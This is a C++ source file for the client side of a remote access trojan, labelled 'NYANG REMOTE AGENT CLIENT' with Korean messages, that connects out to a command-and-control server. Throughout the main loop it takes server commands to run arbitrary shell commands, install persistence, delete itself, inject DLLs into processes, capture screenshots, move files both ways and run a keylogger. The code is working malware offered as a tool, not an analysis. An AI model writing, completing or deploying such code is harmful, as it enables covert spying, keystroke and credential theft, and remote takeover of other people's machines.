#include "../common/socket_common.h"
#include "commands.hpp"
#include <thread>
#include <chrono>
#include <iostream>
#include <fstream>
#include <filesystem>
#include <atomic>
#include <cstring>
#include <cstdlib>

#ifndef CONFIG_SERVER_IP
#define CONFIG_SERVER_IP "127.0.0.1"
#endif

#ifndef CONFIG_SERVER_PORT
#define CONFIG_SERVER_PORT 8080
#endif

namespace {
bool write_file_bytes(const std::string& path, const std::string& data) {
    std::filesystem::path fs_path(path);
    if (fs_path.has_parent_path()) {
        std::error_code ec;
        std::filesystem::create_directories(fs_path.parent_path(), ec);
    }
    std::ofstream out(fs_path, std::ios::binary | std::ios::trunc);
    if (!out) return false;
    out.write(data.data(), static_cast<std::streamsize>(data.size()));
    return out.good();
}
std::string decode_transfer_payload(const std::string& payload, std::string& path, std::string& data) {
    if (payload.size() < sizeof(uint32_t)) return "[!] 잘못된 파일 전송 패킷";
    uint32_t path_len = 0;
    std::memcpy(&path_len, payload.data(), sizeof(path_len));
    size_t offset = sizeof(uint32_t);
    if (payload.size() < offset + path_len) return "[!] 잘못된 파일 전송 패킷";
    path = payload.substr(offset, path_len);
    data = payload.substr(offset + path_len);
    return "";
}
}

int main(int argc, char** argv) {
    if (!init_networking()) {
        std::cerr << "[!] 네트워킹 초기화 실패\n";
        return 1;
    }

    std::string server_ip;
    int server_port = 0;
    if (argc > 2) {
        server_ip = argv[1];
        server_port = std::atoi(argv[2]);
    } else {
        std::cout << "========================================\n";
        std::cout << "        NYANG REMOTE AGENT CLIENT       \n";
        std::cout << "========================================\n";
        std::cout << "[*] C2 서버 IP 입력 (기본값 : " << CONFIG_SERVER_IP << ") : ";
        std::getline(std::cin, server_ip);
        if (server_ip.empty()) server_ip = CONFIG_SERVER_IP;

        std::cout << "[*] C2 서버 포트 입력 (기본값 : " << CONFIG_SERVER_PORT << ") : ";
        std::string port_str;
        std::getline(std::cin, port_str);
        if (port_str.empty()) server_port = CONFIG_SERVER_PORT;
        else server_port = std::atoi(port_str.c_str());
    }
    SocketType sock = INVALID_SOCKET_VAL;
    sockaddr_in server_addr;
    std::memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(server_port);
    inet_pton(AF_INET, server_ip.c_str(), &server_addr.sin_addr);

    std::cout << "[*] C2 서버 (" << server_ip << " : " << server_port << ") 연결을 시도합니다...\n";
    while (true) {
        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) != SOCKET_ERR_VAL) {
            std::cout << "[+] 서버 연결 성공!\n";
            break;
        }
        CLOSE_SOCKET(sock);
        std::this_thread::sleep_for(std::chrono::seconds(3));
    }
    std::string system_info = AgentCommands::collect_system_info();
    send_packet(sock, PacketType::SYSTEM_INFO, system_info);

    std::atomic<bool> keep_running{true};
    std::thread heartbeat_thread([&]() {
        while (keep_running) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            if (!keep_running) break;
            send_packet(sock, PacketType::HEARTBEAT, "ping");
        }
    });
    while (keep_running) {
        PacketHeader header;
        std::string payload;
        
        RecvStatus status = recv_packet(sock, &header, payload);
        if (status == RecvStatus::TIMEOUT) continue;
        if (status == RecvStatus::DISCONNECTED) break;

        switch (header.type) {
            case PacketType::SHELL_CMD: {
                std::string exec_result;
                if (payload == "persist") {
                    exec_result = AgentCommands::install_persistence();
                } else if (payload == "selfdelete") {
                    exec_result = AgentCommands::self_delete();
                } else if (payload.rfind("injectdll ", 0) == 0) {
                    std::istringstream iss(payload);
                    std::string cmd, proc, dll;
                    iss >> cmd >> proc >> dll;
                    exec_result = AgentCommands::inject_dll(proc, dll);
                } else {
                    exec_result = AgentCommands::execute_shell(payload);
                }
                send_packet(sock, PacketType::SHELL_RESULT, exec_result);
                break;
            }
            case PacketType::SCREENSHOT: {
                std::string img_data = AgentCommands::capture_screen();
                if (img_data.substr(0, 3) == "[!]") {
                    send_packet(sock, PacketType::SHELL_RESULT, img_data);
                } else {
                    std::string filename = "screenshot.png";
                    uint32_t path_len = static_cast<uint32_t>(filename.size());
                    std::string transfer_payload(sizeof(path_len), '\0');
                    std::memcpy(transfer_payload.data(), &path_len, sizeof(path_len));
                    transfer_payload += filename;
                    transfer_payload += img_data;
                    send_packet(sock, PacketType::FILE_DATA, transfer_payload);
                }
                break;
            }
            case PacketType::PING: {
                send_packet(sock, PacketType::HEARTBEAT_ACK, "pong");
                break;
            }
            case PacketType::FILE_UPLOAD: {
                std::string path, data;
                std::string error = decode_transfer_payload(payload, path, data);
                if (error.empty()) {
                    bool ok = write_file_bytes(path, data);
                    send_packet(sock, PacketType::FILE_STATUS, ok ? "[+] 파일 업로드 성공" : "[!] 업로드 실패");
                } else {
                    send_packet(sock, PacketType::FILE_STATUS, error);
                }
                break;
            }
            case PacketType::FILE_DOWNLOAD: {
                std::string path, file_data;
                std::string error = decode_transfer_payload(payload, path, file_data);
                if (error.empty()) {
                    std::ifstream input(path, std::ios::binary);
                    if (!input) {
                        send_packet(sock, PacketType::FILE_STATUS, "[!] 파일이 존재하지 않음 : " + path);
                        break;
                    }
                    std::string bytes((std::istreambuf_iterator<char>(input)), std::istreambuf_iterator<char>());
                    uint32_t path_len = static_cast<uint32_t>(path.size());
                    std::string transfer_payload(sizeof(path_len), '\0');
                    std::memcpy(transfer_payload.data(), &path_len, sizeof(path_len));
                    transfer_payload += path;
                    transfer_payload += bytes;
                    send_packet(sock, PacketType::FILE_DATA, transfer_payload);
                } else {
                    send_packet(sock, PacketType::FILE_STATUS, error);
                }
                break;
            }
            case PacketType::DISCONNECT: {
                keep_running = false;
                break;
            }
            case PacketType::KEYLOG_START: {
                AgentCommands::start_keylogger();
                send_packet(sock, PacketType::SHELL_RESULT, "[+] 키로거 수집을 시작했습니다.");
                break;
            }
            case PacketType::KEYLOG_STOP: {
                AgentCommands::stop_keylogger();
                send_packet(sock, PacketType::SHELL_RESULT, "[+] 키로거 수집을 중단했습니다.");
                break;
            }
            case PacketType::KEYLOG_VIEW: {
                send_packet(sock, PacketType::KEYLOG_DATA, AgentCommands::get_keylog());
                break;
            }
            default:
                break;
        }
    }
    keep_running = false;
    if (heartbeat_thread.joinable()) heartbeat_thread.join();
    CLOSE_SOCKET(sock);
    cleanup_networking();
    return 0;
}